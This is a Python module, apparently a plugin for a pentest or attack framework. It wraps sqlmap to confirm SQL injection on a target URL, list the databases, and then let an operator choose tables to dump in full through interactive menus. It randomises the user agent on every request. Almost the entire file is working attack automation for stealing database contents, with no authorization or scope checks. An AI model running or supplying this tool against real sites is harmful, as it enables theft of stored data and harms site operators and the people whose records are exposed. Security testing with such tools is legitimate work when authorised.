import subprocess
import os
import sys

def run_sqlmap_command(command, description):
    """Run sqlmap and return output."""
    print(f"\n[*] {description}...")
    full_output = ""
    try:
        process = subprocess.Popen(
            command,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True
        )
        for line in process.stdout:
            print(line, end='')
            full_output += line
        process.wait()
    except KeyboardInterrupt:
        print("\n[!] Process interrupted by user.")
        return None
    except Exception as e:
        print(f"[!] Error running sqlmap: {e}")
        return None
    return full_output

def parse_databases(output):
    """Finds databases starting with [*]"""
    dbs = []
    capture = False
    for line in output.splitlines():
        if "available databases" in line:
            capture = True
        if capture and line.strip().startswith("[*] "):
            dbs.append(line.strip().replace("[*] ", "").strip())
    return dbs

def parse_tables(output):
    """
    Finds tables. 
    Handles two formats:
    1. [*] table_name
    2. | table_name | (The box format)
    """
    tables = []
    lines = output.splitlines()
    
    for line in lines:
        cleaned = line.strip()
        
        # Method 1: Box format | name |
        if cleaned.startswith("|") and cleaned.endswith("|"):
            # Skip separator lines like +-------+
            if "+" in cleaned: 
                continue
            # Extract name
            t_name = cleaned.strip("|").strip()
            if t_name: 
                tables.append(t_name)
                
        # Method 2: Standard List [*] name
        elif cleaned.startswith("[*] ") and "starting @" not in cleaned and "ending @" not in cleaned:
             tables.append(cleaned.replace("[*] ", "").strip())

    return tables

def run(context):
    target = context.target_url
    tool_path = os.path.join("tools", "sqlmap", "sqlmap.py")
    
    if not os.path.exists(tool_path):
        print(f"[!] Error: sqlmap not found at {tool_path}")
        return

    # --- STEP 1: Scan for Databases ---
    cmd_dbs = [
        sys.executable, tool_path, "-u", target,
        "--batch", "--dbs", "--random-agent", "--level", "1"
    ]
    
    output_dbs = run_sqlmap_command(cmd_dbs, "Scanning for Databases")
    if not output_dbs: return

    # Check vulnerability
    if any(x in output_dbs for x in ["identified the following", "resumed the following", "available databases"]):
        context.vulnerabilities.append({
            "module": "SQL Injection",
            "target": target,
            "details": "SQLMap confirmed injection."
        })
    else:
        print("[-] No vulnerabilities found.")
        return

    databases = parse_databases(output_dbs)
    if not databases:
        print("[-] Parsed 0 databases. Check logs.")
        return

    # --- LOOP 1: Database Menu ---
    while True:
        print("\n" + "="*40)
        print(" [!] DATABASES FOUND")
        print("="*40)
        for idx, db in enumerate(databases):
            print(f" {idx + 1}) {db}")
        print("\n 0) Back to Main Menu")

        try:
            sel = input("\nSelect a DB to explore (ID): ")
            if sel == '0': return # Exit function
            choice = int(sel)
            selected_db = databases[choice - 1]
        except (ValueError, IndexError):
            print("[!] Invalid choice.")
            continue

        # --- LOOP 2: Table Menu ---
        while True:
            # Fetch tables for selected DB
            cmd_tables = [
                sys.executable, tool_path, "-u", target,
                "--batch", "--random-agent", 
                "-D", selected_db, "--tables"
            ]
            
            # We check if we already have the output (optional optimization) 
            # but for now, we just run it. sqlmap caches results so it's fast.
            output_tables = run_sqlmap_command(cmd_tables, f"Fetching tables for '{selected_db}'")
            tables = parse_tables(output_tables)

            if not tables:
                print(f"[-] No tables found in {selected_db}. Try another DB.")
                break # Break inner loop, go back to DB list

            print("\n" + "="*40)
            print(f" [!] TABLES IN '{selected_db}'")
            print("="*40)
            for idx, tbl in enumerate(tables):
                print(f" {idx + 1}) {tbl}")
            print("\n 0) Back to Database List")

            try:
                sel_t = input("\nSelect a table to DUMP (ID): ")
                if sel_t == '0': break # Break inner loop
                choice_t = int(sel_t)
                selected_table = tables[choice_t - 1]
            except (ValueError, IndexError):
                print("[!] Invalid choice.")
                continue

            # --- STEP 3: Dump Data ---
            cmd_dump = [
                sys.executable, tool_path, "-u", target,
                "--batch", "--random-agent",
                "-D", selected_db, "-T", selected_table, "--dump"
            ]
            
            run_sqlmap_command(cmd_dump, f"Dumping data from '{selected_table}'")
            input("\n[+] Dump complete. Press Enter to continue...")
